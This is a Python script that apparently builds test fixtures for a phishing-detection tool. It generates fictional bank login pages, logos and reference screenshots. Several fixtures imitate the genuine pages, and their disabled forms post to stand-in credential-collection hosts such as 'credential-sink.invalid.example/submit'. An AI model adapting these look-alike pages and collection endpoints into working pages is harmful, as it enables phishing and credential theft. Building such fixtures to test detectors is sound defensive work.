"""Generate offline fictional bank HTML test pages & trusted reference PNG screenshots.

All entities are fictional and every interface is clearly watermarked as a non-functional
BankLens demonstration fixture. Zero credentials are collected or submitted.
"""

from __future__ import annotations

import base64
from pathlib import Path
from typing import Dict

import cv2
import numpy as np
from PIL import Image, ImageDraw, ImageFont

BASE_DIR = Path(__file__).resolve().parent.parent
DEMO_PAGES_DIR = BASE_DIR / "demo" / "pages"
REF_DEMO_DIR = BASE_DIR / "references" / "demo"


def _load_font(size: int, bold: bool = False) -> ImageFont.FreeTypeFont | ImageFont.ImageFont:
    candidates = [
        "C:/Windows/Fonts/segoeuib.ttf" if bold else "C:/Windows/Fonts/segoeui.ttf",
        "C:/Windows/Fonts/arialbd.ttf" if bold else "C:/Windows/Fonts/arial.ttf",
        "C:/Windows/Fonts/calibrib.ttf" if bold else "C:/Windows/Fonts/calibri.ttf",
    ]
    for path in candidates:
        if Path(path).is_file():
            return ImageFont.truetype(path, size)
    return ImageFont.load_default()


def _create_brand_logo(
    out_path: Path,
    primary_rgb: tuple,
    accent_rgb: tuple,
    bg_rgb: tuple,
    text_rgb: tuple,
    wordmark: str,
    subtitle: str,
    emblem: str = "shield",
) -> Path:
    """Create a crisp high-contrast PNG logo with rich geometric features for ORB matching."""
    w, h = 320, 84
    img = Image.new("RGB", (w, h), bg_rgb)
    draw = ImageDraw.Draw(img)

    # Rich geometric emblem on the left so ORB detects strong repeatable corners
    cx, cy = 44, 42
    if emblem == "shield":
        pts = [(cx, 12), (cx + 26, 20), (cx + 22, 50), (cx, 70), (cx - 22, 50), (cx - 26, 20)]
        draw.polygon(pts, fill=primary_rgb, outline=accent_rgb, width=3)
        draw.polygon([(cx, 22), (cx + 12, 34), (cx, 56), (cx - 12, 34)], fill=accent_rgb)
        draw.ellipse((cx - 5, cy - 10, cx + 5, cy), fill=bg_rgb)
    elif emblem == "diamond":
        outer = [(cx, 10), (cx + 30, cy), (cx, 74), (cx - 30, cy)]
        inner = [(cx, 22), (cx + 18, cy), (cx, 62), (cx - 18, cy)]
        draw.polygon(outer, fill=primary_rgb, outline=accent_rgb, width=3)
        draw.polygon(inner, fill=accent_rgb)
        draw.rectangle((cx - 6, cy - 6, cx + 6, cy + 6), fill=primary_rgb)
    else:  # sunburst / octagon
        r = 28
        pts = [
            (cx + r * np.cos(a), cy + r * np.sin(a))
            for a in np.linspace(0, 2 * np.pi, 9)[:-1]
        ]
        draw.polygon(pts, fill=primary_rgb, outline=accent_rgb, width=3)
        draw.polygon([(cx, 20), (cx + 14, cy + 8), (cx - 14, cy + 8)], fill=accent_rgb)
        draw.line([(cx - 18, cy + 14), (cx + 18, cy + 14)], fill=accent_rgb, width=3)

    # Subtle registration bars for distinctive visual signature
    draw.rectangle((82, 16, 86, 68), fill=accent_rgb)

    f_main = _load_font(24, bold=True)
    f_sub = _load_font(12, bold=False)
    draw.text((98, 17), wordmark, fill=text_rgb, font=f_main)
    draw.text((99, 49), subtitle, fill=accent_rgb, font=f_sub)

    out_path.parent.mkdir(parents=True, exist_ok=True)
    img.save(out_path, "PNG")
    return out_path


def _img_data_uri(path: Path) -> str:
    data = base64.b64encode(path.read_bytes()).decode("ascii")
    return f"data:image/png;base64,{data}"


def _build_apex_html(logo_uri: str, banner_note: str, form_action: str = "/demo-nonfunctional") -> str:
    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Apex Trust Bank — Retail NetBanking Portal (DEMO)</title>
<style>
  * {{ box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Arial, sans-serif; }}
  body {{ background: #eef3fb; color: #0f1f3d; width: 1280px; height: 800px; overflow: hidden; }}
  .demo-bar {{ background: #0a1628; color: #9ec0f5; font-size: 11px; padding: 5px 28px; display: flex; justify-content: space-between; letter-spacing: 0.4px; }}
  header {{ background: #0d254f; padding: 14px 44px; display: flex; align-items: center; justify-content: space-between; border-bottom: 4px solid #f0b429; }}
  header img.brand-logo {{ height: 64px; width: auto; display: block; }}
  nav a {{ color: #dbe7fb; text-decoration: none; margin-left: 26px; font-size: 14px; font-weight: 500; }}
  .main {{ display: flex; padding: 48px 54px; gap: 46px; align-items: stretch; height: 620px; }}
  .hero {{ flex: 1.15; background: linear-gradient(135deg, #0d254f 0%, #19438a 100%); color: #fff; border-radius: 14px; padding: 44px; display: flex; flex-direction: column; justify-content: space-between; box-shadow: 0 12px 28px rgba(13,37,79,0.18); }}
  .hero h1 {{ font-size: 36px; line-height: 1.2; margin-bottom: 16px; }}
  .hero p {{ font-size: 16px; color: #d6e4fb; line-height: 1.6; max-width: 500px; }}
  .badge-grid {{ display: flex; gap: 14px; margin-top: 24px; }}
  .badge {{ background: rgba(255,255,255,0.11); border: 1px solid rgba(240,180,41,0.5); border-radius: 8px; padding: 12px 16px; flex: 1; font-size: 12px; color: #f6e7b8; }}
  .badge strong {{ display: block; font-size: 14px; color: #fff; margin-bottom: 4px; }}
  .login-card {{ flex: 0.85; background: #ffffff; border-radius: 14px; padding: 38px 36px; border-top: 6px solid #0d254f; box-shadow: 0 12px 30px rgba(13,37,79,0.14); display: flex; flex-direction: column; justify-content: space-between; }}
  .login-card h2 {{ font-size: 24px; color: #0d254f; margin-bottom: 6px; }}
  .subtitle {{ font-size: 13px; color: #546684; margin-bottom: 24px; }}
  label {{ display: block; font-size: 13px; font-weight: 600; color: #1b325c; margin-bottom: 6px; }}
  input[type="text"], input[type="password"] {{ width: 100%; padding: 12px 14px; border: 1.5px solid #c6d3e8; border-radius: 8px; margin-bottom: 18px; font-size: 14px; background: #f8fbff; }}
  button.primary-btn {{ width: 100%; padding: 14px; background: #0d254f; color: #ffffff; border: none; border-radius: 8px; font-size: 15px; font-weight: 700; cursor: pointer; letter-spacing: 0.3px; }}
  .links {{ display: flex; justify-content: space-between; margin-top: 16px; font-size: 12px; color: #19438a; }}
  .notice {{ margin-top: 18px; background: #fff8e1; border-left: 4px solid #f0b429; padding: 10px 12px; font-size: 11px; color: #5f4700; }}
  footer {{ text-align: center; font-size: 11px; color: #5c6e8a; padding: 10px; }}
</style>
</head>
<body>
  <div class="demo-bar">
    <span>BANKLENS DEMO FIXTURE — FICTIONAL ENTITY / NON-FUNCTIONAL TEST INTERFACE</span>
    <span>{banner_note}</span>
  </div>
  <header>
    <img class="brand-logo" data-brand-logo="true" src="{logo_uri}" alt="Apex Trust Bank Logo">
    <nav>
      <a href="#">Personal</a>
      <a href="#">Corporate</a>
      <a href="#">Security Tips</a>
      <a href="#">Support</a>
    </nav>
  </header>
  <div class="main">
    <section class="hero">
      <div>
        <h1>Welcome to Apex Trust Digital Banking</h1>
        <p>Manage everyday transfers, statements, and deposit accounts securely through our desktop portal with continuous session verification.</p>
        <div class="badge-grid">
          <div class="badge"><strong>TLS 1.3 Verified</strong>Always verify the official address bar before signing in.</div>
          <div class="badge"><strong>Zero OTP Calls</strong>Apex Trust never requests passwords or codes via phone.</div>
        </div>
      </div>
      <div style="font-size:12px;color:#b8d0f7;">Fictional Reference Layout • ID: demo-apex • Desktop 1280×800</div>
    </section>
    <section class="login-card">
      <div>
        <h2>Retail Portal Sign In</h2>
        <div class="subtitle">Demo interface only — do not enter real credentials.</div>
        <form action="{form_action}" method="post" onsubmit="return false;">
          <label for="u">Customer ID</label>
          <input id="u" type="text" placeholder="Demo field (disabled)" disabled>
          <label for="p">Portal Password</label>
          <input id="p" type="password" placeholder="Demo field (disabled)" disabled>
          <button class="primary-btn" type="button">Continue to Banking</button>
        </form>
        <div class="links">
          <span>Reset Access</span>
          <span>Register New Device</span>
        </div>
      </div>
      <div class="notice">Security Notice: Non-functional visual test fixture for BankLens evaluation.</div>
    </section>
  </div>
  <footer>© 2026 Apex Trust Bank (Fictional Demo Entity) — RFC 2606 .test demonstration environment</footer>
</body>
</html>"""


def _build_meridian_html(logo_uri: str) -> str:
    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Meridian National Bank — NetBanking Gateway (DEMO)</title>
<style>
  * {{ box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Arial, sans-serif; }}
  body {{ background: linear-gradient(180deg, #063d2d 0%, #0b5d44 42%, #ebf5f0 42%, #ebf5f0 100%); width: 1280px; height: 800px; overflow: hidden; color: #103227; }}
  .demo-bar {{ background: #04281d; color: #8ee5c4; font-size: 11px; padding: 5px 28px; display: flex; justify-content: space-between; }}
  .top-logo {{ display: flex; justify-content: center; padding-top: 28px; padding-bottom: 24px; }}
  .top-logo img.brand-logo {{ height: 74px; width: auto; }}
  .card-wrap {{ display: flex; justify-content: center; margin-top: 12px; }}
  .portal-card {{ width: 520px; background: #fff; border-radius: 16px; padding: 38px 42px; box-shadow: 0 18px 36px rgba(6,61,45,0.22); border-top: 6px solid #20c997; }}
  .portal-card h1 {{ font-size: 25px; text-align: center; margin-bottom: 8px; color: #063d2d; }}
  .portal-card p.desc {{ font-size: 13px; text-align: center; color: #477061; margin-bottom: 26px; }}
  label {{ display: block; font-size: 13px; font-weight: 600; margin-bottom: 6px; }}
  input {{ width: 100%; padding: 12px 14px; border: 1.5px solid #b8d8cb; border-radius: 8px; margin-bottom: 18px; background: #f4faf7; }}
  button {{ width: 100%; padding: 14px; border: none; border-radius: 8px; background: #0b5d44; color: #fff; font-size: 15px; font-weight: 700; }}
  .pill-row {{ display: flex; justify-content: space-between; margin-top: 20px; gap: 10px; }}
  .pill {{ flex: 1; text-align: center; font-size: 11px; padding: 8px; border-radius: 6px; background: #e8f6f0; color: #0b5d44; border: 1px solid #bde5d5; }}
  footer {{ text-align: center; margin-top: 40px; font-size: 12px; color: #365c4e; }}
</style>
</head>
<body>
  <div class="demo-bar">
    <span>BANKLENS DEMO FIXTURE — FICTIONAL ENTITY / NON-FUNCTIONAL TEST INTERFACE</span>
    <span>REFERENCE: meridianbank.demo.test</span>
  </div>
  <div class="top-logo">
    <img class="brand-logo" data-brand-logo="true" src="{logo_uri}" alt="Meridian National Bank Logo">
  </div>
  <div class="card-wrap">
    <div class="portal-card">
      <h1>Meridian NetBanking Access</h1>
      <p class="desc">Centered desktop reference portal • Non-functional demo form</p>
      <form action="/demo-nonfunctional" method="post" onsubmit="return false;">
        <label>User ID / Account Alias</label>
        <input type="text" placeholder="Demo field (disabled)" disabled>
        <label>Internet Banking Password</label>
        <input type="password" placeholder="Demo field (disabled)" disabled>
        <button type="button">Sign In Securely</button>
      </form>
      <div class="pill-row">
        <div class="pill">Encrypted Session</div>
        <div class="pill">Branch Locator</div>
        <div class="pill">Report Fraud</div>
      </div>
    </div>
  </div>
  <footer>© 2026 Meridian National Bank (Fictional Demo Entity) — RFC 2606 .test domain</footer>
</body>
</html>"""


def _build_solstice_html(logo_uri: str, banner_note: str, form_action: str = "/demo-nonfunctional") -> str:
    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Solstice Federal Bank — Client Access (DEMO)</title>
<style>
  * {{ box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Arial, sans-serif; }}
  body {{ display: flex; flex-direction: column; width: 1280px; height: 800px; overflow: hidden; background: #faf5f3; color: #2b1414; }}
  .demo-bar {{ background: #260d0f; color: #f6c2b8; font-size: 11px; padding: 5px 28px; display: flex; justify-content: space-between; }}
  .layout {{ display: flex; flex: 1; }}
  aside {{ width: 450px; background: linear-gradient(160deg, #5e1722 0%, #8e2436 100%); color: #fff; padding: 40px 38px; display: flex; flex-direction: column; justify-content: space-between; border-right: 6px solid #f59e0b; }}
  aside img.brand-logo {{ height: 70px; width: auto; }}
  aside h1 {{ font-size: 32px; line-height: 1.25; margin-top: 32px; margin-bottom: 14px; }}
  aside p {{ font-size: 15px; color: #f9d8dd; line-height: 1.6; }}
  .stats {{ border-top: 1px solid rgba(255,255,255,0.22); padding-top: 20px; font-size: 12px; color: #fde68a; }}
  main {{ flex: 1; padding: 76px 104px; display: flex; flex-direction: column; justify-content: center; }}
  .box {{ background: #fff; border-radius: 12px; padding: 40px; border: 1px solid #e7d5d7; box-shadow: 0 10px 26px rgba(94,23,34,0.10); }}
  .box h2 {{ font-size: 26px; color: #5e1722; margin-bottom: 8px; }}
  .box p {{ font-size: 13px; color: #6c4d52; margin-bottom: 24px; }}
  label {{ display: block; font-size: 13px; font-weight: 600; color: #47141d; margin-bottom: 6px; }}
  input {{ width: 100%; padding: 13px 14px; border: 1.5px solid #dec6c9; border-radius: 8px; margin-bottom: 18px; background: #fff9f9; }}
  button {{ width: 100%; padding: 14px; background: #8e2436; color: #fff; border: none; border-radius: 8px; font-size: 15px; font-weight: 700; }}
  .warn {{ margin-top: 18px; font-size: 11px; color: #7c4d00; background: #fef3c7; border-left: 4px solid #f59e0b; padding: 10px 12px; }}
</style>
</head>
<body>
  <div class="demo-bar">
    <span>BANKLENS DEMO FIXTURE — FICTIONAL ENTITY / NON-FUNCTIONAL TEST INTERFACE</span>
    <span>{banner_note}</span>
  </div>
  <div class="layout">
    <aside>
      <div>
        <img class="brand-logo" data-brand-logo="true" src="{logo_uri}" alt="Solstice Federal Bank Logo">
        <h1>Secure Client Workspace</h1>
        <p>Check balances, review institutional alerts, and manage treasury settings from our verified portal.</p>
      </div>
      <div class="stats">
        <strong>Independent Login Verification:</strong> Not configured in registry.<br>
        Recovery returns institutional website only.
      </div>
    </aside>
    <main>
      <div class="box">
        <h2>Sign In to Solstice Federal</h2>
        <p>Fictional offline test interface — zero credentials processed.</p>
        <form action="{form_action}" method="post" onsubmit="return false;">
          <label>Client Access Code</label>
          <input type="text" placeholder="Demo field (disabled)" disabled>
          <label>Passphrase</label>
          <input type="password" placeholder="Demo field (disabled)" disabled>
          <button type="button">Access Account</button>
        </form>
        <div class="warn">Notice: This page is a non-functional BankLens demonstration artifact.</div>
      </div>
    </main>
  </div>
</body>
</html>"""


def _build_apex_partial_html(logo_uri: str) -> str:
    """Scenario 3: Same logo & login intent, shifted layout and altered colours on bad host."""
    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Account Verification Update — Apex Trust (DEMO)</title>
<style>
  * {{ box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Arial, sans-serif; }}
  body {{ background: #d8dee8; width: 1280px; height: 800px; overflow: hidden; color: #1c2738; }}
  .demo-bar {{ background: #3b1111; color: #fecaca; font-size: 11px; padding: 5px 28px; display: flex; justify-content: space-between; }}
  .wrap {{ display: flex; justify-content: center; align-items: center; height: 740px; flex-direction: column; }}
  .card {{ width: 470px; background: #ffffff; border-radius: 10px; padding: 34px; box-shadow: 0 12px 24px rgba(0,0,0,0.12); border: 2px solid #9aa8bd; }}
  .logo-box {{ background: #0d254f; padding: 12px 18px; border-radius: 8px; display: flex; justify-content: center; margin-bottom: 20px; }}
  .logo-box img.brand-logo {{ height: 58px; width: auto; }}
  h2 {{ font-size: 20px; text-align: center; margin-bottom: 8px; color: #8c2222; }}
  p {{ font-size: 13px; text-align: center; color: #526073; margin-bottom: 20px; }}
  input {{ width: 100%; padding: 11px 12px; border: 1px solid #9ca8b8; border-radius: 6px; margin-bottom: 14px; background: #f5f7fa; }}
  button {{ width: 100%; padding: 12px; background: #c2410c; color: #fff; border: none; border-radius: 6px; font-weight: 700; font-size: 14px; }}
  .foot {{ margin-top: 16px; font-size: 11px; text-align: center; color: #66758a; }}
</style>
</head>
<body>
  <div class="demo-bar">
    <span>BANKLENS DEMO FIXTURE — SCENARIO 3 (PARTIAL MATCH / ALTERED LAYOUT)</span>
    <span>SIMULATED HOST: secure-auth-update.invalid.example</span>
  </div>
  <div class="wrap">
    <div class="card">
      <div class="logo-box">
        <img class="brand-logo" data-brand-logo="true" src="{logo_uri}" alt="Apex Trust Bank Logo">
      </div>
      <h2>Urgent Account Check (Simulated)</h2>
      <p>Retains reference logo inside a different layout and orange/grey colour scheme.</p>
      <form action="https://data-drop.invalid.example/collect" method="post" onsubmit="return false;">
        <input type="text" placeholder="Demo field (disabled)" disabled>
        <input type="password" placeholder="Demo field (disabled)" disabled>
        <button type="button">Verify Now</button>
      </form>
      <div class="foot">Non-functional test interface — no credentials collected.</div>
    </div>
  </div>
</body>
</html>"""


def _build_apex_redesigned_html() -> str:
    """Scenario 5: Official domain hosting a completely redesigned visual layout."""
    return """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Apex Trust Bank — New Minimal Portal Preview (DEMO)</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Arial, sans-serif; }
  body { background: #ffffff; color: #121826; width: 1280px; height: 800px; overflow: hidden; }
  .demo-bar { background: #1e293b; color: #bae6fd; font-size: 11px; padding: 5px 28px; display: flex; justify-content: space-between; }
  header { padding: 26px 80px; border-bottom: 1px solid #e2e8f0; display: flex; justify-content: space-between; align-items: center; }
  .brand-text { font-size: 26px; font-weight: 800; letter-spacing: 2px; color: #0ea5e9; }
  .grid { display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 28px; padding: 60px 80px; }
  .tile { background: #f1f5f9; border-radius: 18px; padding: 34px; height: 260px; display: flex; flex-direction: column; justify-content: space-between; border: 1px solid #cbd5e1; }
  .tile h2 { font-size: 22px; color: #0f172a; }
  .tile p { font-size: 14px; color: #475569; line-height: 1.5; }
  .cta { margin: 0 80px; background: #0f172a; color: #ffffff; border-radius: 18px; padding: 34px 48px; display: flex; justify-content: space-between; align-items: center; }
  .cta button { background: #38bdf8; color: #0f172a; border: none; border-radius: 10px; padding: 14px 30px; font-weight: 700; font-size: 15px; }
</style>
</head>
<body>
  <div class="demo-bar">
    <span>BANKLENS DEMO FIXTURE — SCENARIO 5 (REDESIGNED VISUAL UPDATE)</span>
    <span>SIMULATED HOST: apextrust.demo.test (VERIFIED)</span>
  </div>
  <header>
    <div class="brand-text">APEX • NEXT</div>
    <div style="font-size:14px;color:#475569;">Modern Banking Interface Preview v2.0</div>
  </header>
  <div class="grid">
    <div class="tile"><h2>Unified Accounts</h2><p>Simplified dashboard bringing personal savings and cards into a single light-mode view.</p><span style="color:#0284c7;font-weight:700;">Preview →</span></div>
    <div class="tile"><h2>Passkey Access</h2><p>Hardware-backed sign-in replaces legacy static portal banners and boxed forms.</p><span style="color:#0284c7;font-weight:700;">Learn More →</span></div>
    <div class="tile"><h2>Instant Alerts</h2><p>Real-time device authorization notifications directly on your trusted handset.</p><span style="color:#0284c7;font-weight:700;">Configure →</span></div>
  </div>
  <div class="cta">
    <div>
      <h2 style="font-size:24px;margin-bottom:6px;">Continue to Apex Trust v2</h2>
      <p style="color:#cbd5e1;font-size:14px;">Served from verified domain apextrust.demo.test with redesigned visual structure.</p>
    </div>
    <button type="button">Launch Preview</button>
  </div>
</body>
</html>"""


def _build_unrelated_bookshop_html() -> str:
    """Scenario 4: Completely unrelated non-banking website."""
    return """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Harbor Books & Coffee — Independent Catalog</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; font-family: Georgia, serif; }
  body { background: #fdf6ec; color: #3a2618; width: 1280px; height: 800px; overflow: hidden; }
  .banner { background: #5a3825; color: #fce8d5; padding: 28px 68px; display: flex; justify-content: space-between; align-items: center; }
  .banner h1 { font-size: 30px; }
  .hero { padding: 48px 68px; background: #f2dfc8; display: flex; justify-content: space-between; align-items: center; border-bottom: 3px dashed #c89d7c; }
  .hero h2 { font-size: 40px; margin-bottom: 12px; color: #472814; }
  .hero p { font-size: 17px; max-width: 600px; line-height: 1.5; color: #613d26; }
  .badge { background: #d97706; color: #fff; padding: 18px 26px; border-radius: 50%; font-size: 16px; font-weight: bold; text-align: center; }
  .shelves { display: grid; grid-template-columns: repeat(4, 1fr); gap: 24px; padding: 44px 68px; }
  .book { background: #fff; border: 1px solid #e0c8b0; border-radius: 8px; padding: 20px; height: 270px; display: flex; flex-direction: column; justify-content: space-between; }
  .cover { height: 140px; border-radius: 6px; margin-bottom: 12px; }
  .title { font-size: 16px; font-weight: bold; }
  .author { font-size: 13px; color: #7a553d; }
</style>
</head>
<body>
  <div class="banner">
    <h1>Harbor Books &amp; Coffee</h1>
    <div style="font-size:14px;">Fiction • Essays • Roast Menu • Reading Room</div>
  </div>
  <div class="hero">
    <div>
      <h2>Autumn Reading Recommendations</h2>
      <p>Browse curated novels, coastal architecture photo books, and single-origin espresso pours at our neighborhood bookstore.</p>
    </div>
    <div class="badge">Open Daily<br>9 AM – 8 PM</div>
  </div>
  <div class="shelves">
    <div class="book"><div class="cover" style="background:#7c2d12;"></div><div class="title">The Lighthouse Keeper</div><div class="author">E. Mercer</div></div>
    <div class="book"><div class="cover" style="background:#365314;"></div><div class="title">Botanical Trails</div><div class="author">S. Rao</div></div>
    <div class="book"><div class="cover" style="background:#9a3412;"></div><div class="title">Paper &amp; Press</div><div class="author">L. Kim</div></div>
    <div class="book"><div class="cover" style="background:#854d0e;"></div><div class="title">Morning Brews</div><div class="author">D. Patel</div></div>
  </div>
</body>
</html>"""


def build_all_demo_assets() -> Dict[str, str]:
    """Generate logos, HTML fixtures, and real Playwright-rendered reference PNGs."""
    DEMO_PAGES_DIR.mkdir(parents=True, exist_ok=True)
    REF_DEMO_DIR.mkdir(parents=True, exist_ok=True)

    # 1. Generate distinctive geometric logos for the 3 fictional demo banks
    apex_logo = _create_brand_logo(
        REF_DEMO_DIR / "demo-apex" / "logo.png",
        primary_rgb=(25, 67, 138),
        accent_rgb=(240, 180, 41),
        bg_rgb=(13, 37, 79),
        text_rgb=(255, 255, 255),
        wordmark="APEX TRUST",
        subtitle="BANKING DEMO",
        emblem="shield",
    )
    meridian_logo = _create_brand_logo(
        REF_DEMO_DIR / "demo-meridian" / "logo.png",
        primary_rgb=(11, 93, 68),
        accent_rgb=(32, 201, 151),
        bg_rgb=(6, 61, 45),
        text_rgb=(255, 255, 255),
        wordmark="MERIDIAN",
        subtitle="NATIONAL DEMO",
        emblem="diamond",
    )
    solstice_logo = _create_brand_logo(
        REF_DEMO_DIR / "demo-solstice" / "logo.png",
        primary_rgb=(142, 36, 54),
        accent_rgb=(245, 158, 11),
        bg_rgb=(94, 23, 34),
        text_rgb=(255, 255, 255),
        wordmark="SOLSTICE",
        subtitle="FEDERAL DEMO",
        emblem="sunburst",
    )

    apex_uri = _img_data_uri(apex_logo)
    meridian_uri = _img_data_uri(meridian_logo)
    solstice_uri = _img_data_uri(solstice_logo)

    # 2. Write all HTML test fixtures (non-functional, zero credential collection)
    files = {
        "apex_genuine.html": _build_apex_html(
            apex_uri, "SIMULATED HOST: apextrust.demo.test (VERIFIED)", "/demo-nonfunctional"
        ),
        "apex_impersonation.html": _build_apex_html(
            apex_uri,
            "SIMULATED HOST: apextrust-verify-portal.invalid.example (UNAUTHORIZED)",
            "https://credential-sink.invalid.example/submit",
        ),
        "apex_partial.html": _build_apex_partial_html(apex_uri),
        "apex_redesigned.html": _build_apex_redesigned_html(),
        "meridian_genuine.html": _build_meridian_html(meridian_uri),
        "solstice_genuine.html": _build_solstice_html(
            solstice_uri, "REFERENCE: solsticefederal.demo.test", "/demo-nonfunctional"
        ),
        "solstice_impersonation.html": _build_solstice_html(
            solstice_uri,
            "SIMULATED HOST: solstice-kyc-alert.invalid.example (UNAUTHORIZED)",
            "https://solstice-drop.invalid.example/login",
        ),
        "unrelated_bookshop.html": _build_unrelated_bookshop_html(),
    }
    for name, html in files.items():
        (DEMO_PAGES_DIR / name).write_text(html, encoding="utf-8")

    # 3. Render the 3 trusted reference screenshots via real Playwright Chromium
    from playwright.sync_api import sync_playwright
    from demo.server import serve_demo_pages
    from engines.observation import launch_headless_chromium

    targets = [
        ("apex_genuine.html", REF_DEMO_DIR / "demo-apex" / "login_desktop.png"),
        ("meridian_genuine.html", REF_DEMO_DIR / "demo-meridian" / "login_desktop.png"),
        ("solstice_genuine.html", REF_DEMO_DIR / "demo-solstice" / "login_desktop.png"),
    ]
    rendered: Dict[str, str] = {}
    with serve_demo_pages(DEMO_PAGES_DIR) as (host, port):
        with sync_playwright() as pw:
            browser = launch_headless_chromium(pw)
            context = browser.new_context(viewport={"width": 1280, "height": 800})
            page = context.new_page()
            for html_name, out_png in targets:
                url = f"http://{host}:{port}/{html_name}"
                page.goto(url, wait_until="load")
                page.wait_for_timeout(200)
                png_bytes = page.screenshot(full_page=False, type="png")
                out_png.parent.mkdir(parents=True, exist_ok=True)
                out_png.write_bytes(png_bytes)
                # Sanity check decodable via OpenCV
                img = cv2.imdecode(np.frombuffer(png_bytes, dtype=np.uint8), cv2.IMREAD_COLOR)
                if img is None:
                    raise RuntimeError(f"Failed to decode rendered screenshot {out_png}")
                rendered[html_name] = str(out_png)
            context.close()
            browser.close()

    return rendered


if __name__ == "__main__":
    out = build_all_demo_assets()
    for k, v in out.items():
        print(f"Rendered {k} -> {v}")
